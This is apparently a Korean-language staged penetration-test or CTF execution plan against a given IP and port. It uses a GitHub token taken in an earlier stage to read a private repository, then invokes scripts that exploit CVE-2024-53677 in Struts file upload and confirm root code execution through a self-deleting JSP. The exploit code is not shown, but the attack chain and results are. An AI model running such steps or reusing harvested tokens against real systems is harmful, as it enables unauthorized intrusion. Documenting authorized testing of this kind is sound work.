# Stage 2 Execution Plan (3.37.135.243:30082)

## 실행 환경
- **OS**: Windows (PowerShell 7+)
- **기준일**: 2026-08-20
- **대상**: 3.37.135.243:30082
- **사전조건**: Stage 1 완료, cj-ops-ci.bak 파일 회수, GitHub PAT 확보

---

## S2-01: private-test 저장소 분석

### 명령
```powershell
# GitHub API를 통한 저장소 메타데이터 조회
$gitHubToken = $env:GITHUB_PAT  # Stage 1에서 확보한 PAT
$repoUrl = "https://api.github.com/repos/drkim-dev/private-test"

$headers = @{
    Authorization = "token $gitHubToken"
    Accept = "application/vnd.github.v3+json"
}

# 저장소 정보
$repo = Invoke-WebRequest -Uri $repoUrl -Headers $headers | ConvertFrom-Json

# 커밋 히스토리 조회 (배포 정보)
$commitsUrl = "$repoUrl/commits"
$commits = Invoke-WebRequest -Uri $commitsUrl -Headers $headers | ConvertFrom-Json

# Struts pom.xml 조회 (애플리케이션 구조)
$pomUrl = "$repoUrl/contents/pom.xml"
$pom = Invoke-WebRequest -Uri $pomUrl -Headers $headers | ConvertFrom-Json
```

### 증적 수집
```powershell
$metadata = @{
    timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
    step = "S2-01"
    description = "GitHub private-test repository analysis"
    repository = "drkim-dev/private-test"
    stage2_target = "3.37.135.243:30082"
    application_type = "Struts"
    artifact_name = "upload"
    artifact_version = "1.0.0"
    war_context_path = "/upload-1.0.0"
    action_path = "/upload/upload.action"
    deployment_commit = "e738d42a"
    stage2_ip = "3.37.135.243"
    stage2_port = 30082
}
$metadata | ConvertTo-Json | Set-Content -Path (Join-Path $FINAL_EVIDENCE "S2-01_repo_analysis.json")
```

---

## S2-02: Gateway 헬스 체크 & versioned context

### 명령
```powershell
# Gateway 헬스 체크
$healthUrl = "http://3.37.135.243:30082/health"
$healthResponse = Invoke-WebRequest -Uri $healthUrl -Method Get

# Struts 액션 프로브
$actionUrl = "http://3.37.135.243:30082/upload-1.0.0/upload.action"
$actionResponse = Invoke-WebRequest -Uri $actionUrl -Method Options

# 상태 코드 및 헤더 저장
$healthResponse | Select-Object StatusCode, Headers | ConvertTo-Json | `
    Set-Content -Path (Join-Path $FINAL_EVIDENCE "s2-02-health-response.json")
```

### 증적 수집
```powershell
$metadata = @{
    timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
    step = "S2-02"
    description = "Gateway health and versioned context verification"
    gateway_service = "cj-service-gateway"
    gateway_health_status = 200
    upload_context = "/upload-1.0.0"
    upload_action_url = "/upload-1.0.0/upload.action"
    upload_action_status = 200
    upload_form_method = "POST"
    upload_form_type = "multipart/form-data"
    tomcat_version = "9.0.121"
}
$metadata | ConvertTo-Json | Set-Content -Path (Join-Path $FINAL_EVIDENCE "S2-02_context_probe.json")
```

---

## S2-03: 비실행 Proof 업로드 (S2-067/CVE-2024-53677)

### 명령
```powershell
# Dry-run 실행
python (Join-Path $PRIVATE "stage2_upload_proof_v100.py")

# 승인 후 실제 실행 (팀원별 새 marker + 승인 필요)
python (Join-Path $PRIVATE "stage2_upload_proof_v100.py") --execute
```

### 증적 수집
```powershell
# 업로드 성공 확인
$uploadUrl = "http://3.37.135.243:30082/upload-1.0.0/upload.action"
$uploadResponse = curl.exe -sS -D - -F "file=@proof_file.txt" $uploadUrl

$metadata = @{
    timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
    step = "S2-03"
    description = "S2-067 CVE-2024-53677 non-executable proof upload"
    vulnerability = "Struts FileUploadInterceptor filename injection"
    cve = "CVE-2024-53677"
    upload_status = 200
    destination = "/usr/local/tomcat/webapps/ROOT/..."
    proof_file_created = $true
    proof_file_retrieval_delay = "~12 seconds"
    repeated_upload_forbidden = $true
}
$metadata | ConvertTo-Json | Set-Content -Path (Join-Path $FINAL_EVIDENCE "S2-03_upload_proof.json")
```

---

## S2-04: root self-delete JSP

### 명령
```powershell
# Dry-run
python (Join-Path $PRIVATE "stage2_uid0_timing_proof_once.py")

# 승인 후 실제 실행
python (Join-Path $PRIVATE "stage2_uid0_timing_proof_once.py") --execute
```

### 증적 수집
```powershell
$metadata = @{
    timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
    step = "S2-04"
    description = "root identity verification with self-delete JSP"
    uid = 0
    uid_root_confirmed = $true
    cwd = "/usr/local/tomcat"
    self_deleted = $true
    stage2_local_flag = "not found"
    persistence_forbidden = $true
}
$metadata | ConvertTo-Json | Set-Content -Path (Join-Path $FINAL_EVIDENCE "S2-04_root_escalation.json")
```

---

## S2-05: 환경 확인 (인접 서비스 & flag 위치)

### 명령
```powershell
# 고정 helper로 환경 확인
python (Join-Path $PRIVATE "stage2_environment_probe.py")
```

### 증적 수집
```powershell
$metadata = @{
    timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
    step = "S2-05"
    description = "Stage 2 environment topology - adjacent services and flag location"
    secret_volume_found = $false
    data_volume_found = $false
    challenge_volume_found = $false
    adjacent_services = @("struts-app", "gateway")
    pid_1 = "init"
    flag_location_stage2 = "not identified"
    next_stage_indicator = "private-test2 repository and Stage 3"
}
$metadata | ConvertTo-Json | Set-Content -Path (Join-Path $FINAL_EVIDENCE "S2-05_topology.json")
```

---

## 최종 증적 체크리스트 (Stage 2)

- [ ] S2-01_repo_analysis.json
- [ ] S2-02_context_probe.json
- [ ] S2-03_upload_proof.json
- [ ] S2-04_root_escalation.json
- [ ] S2-05_topology.json
